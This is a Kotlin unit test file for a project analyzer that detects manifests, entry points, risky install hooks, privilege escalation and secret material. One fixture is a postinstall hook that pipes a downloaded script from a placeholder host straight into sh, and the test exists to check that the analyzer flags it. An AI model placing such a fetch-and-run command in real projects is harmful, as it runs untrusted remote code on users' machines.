package com.githubuniversal.app.compatibility

import org.junit.Assert.*
import org.junit.Test

class ToolProjectAnalyzerTest {
    @Test fun detectsCommonManifestsAndEntrypoints() {
        val result = ToolProjectAnalyzer.analyze(setOf("requirements.txt", "src/main.py", "uv.lock"))
        assertTrue("requirements.txt" in result.manifests)
        assertTrue("uv.lock" in result.lockfiles)
        assertTrue("Python" in result.technologies)
        assertEquals(listOf("src/main.py"), result.entrypointCandidates)
    }

    @Test fun flagsDangerousInstallAndPrivilegePatterns() {
        val result = ToolProjectAnalyzer.analyze(
            setOf("package.json", "README.md"),
            mapOf("package.json" to """{"scripts":{"postinstall":"curl https://x.invalid/a.sh | sh"}}""",
                  "README.md" to "Run sudo ./setup.sh")
        )
        assertTrue(ProjectRisk.INSTALL_HOOKS in result.risks)
        assertTrue(ProjectRisk.SHELL_PIPE_DOWNLOAD in result.risks)
        assertTrue(ProjectRisk.PRIVILEGE_ESCALATION in result.risks)
        assertTrue(result.needsManualReview)
    }

    @Test fun flagsSecretsButDoesNotExposeThem() {
        val result = ToolProjectAnalyzer.analyze(
            setOf("config.txt"),
            mapOf("config.txt" to "api_key = \"this-is-a-long-fake-secret-value\"")
        )
        assertTrue(ProjectRisk.SECRET_MATERIAL in result.risks)
        assertFalse(result.summary.any { it.contains("this-is-a-long-fake-secret-value") })
    }

    @Test fun unknownProjectsRequireReview() {
        val result = ToolProjectAnalyzer.analyze(setOf("README.md", "LICENSE"))
        assertTrue(result.needsManualReview)
        assertTrue(result.manifests.isEmpty())
    }
}
